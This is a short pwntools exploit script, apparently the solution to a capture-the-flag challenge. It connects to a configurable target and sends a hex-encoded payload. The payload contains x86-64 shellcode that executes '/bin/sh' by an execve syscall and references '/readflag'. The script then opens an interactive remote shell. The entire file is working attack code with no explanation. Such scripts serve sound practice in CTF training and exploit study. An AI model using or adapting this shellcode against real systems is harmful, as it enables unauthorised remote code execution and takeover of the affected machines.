# SPDX-FileCopyrightText: 2026 xtea418
#
# SPDX-License-Identifier: GPL-3.0-or-later

import os

import pwn

host, port = os.environ.get("TARGET", "localhost:1337").split(":")
port = int(port)

rem = pwn.remote(host, port)

# see old/solve.py for construction
rem.send(
    bytes.fromhex(
        "333500000000400035000000004d2500000000545e6a505a683f3500005d66312d000000003030002f72656164666c6167006164616161656161614881c4000400006a6848b82f62696e2f2f2f73504889e768726901018134240101010131f6566a085e4801e6564889e631d26a3b580f05"
    )
)

# shell !!
rem.interactive()
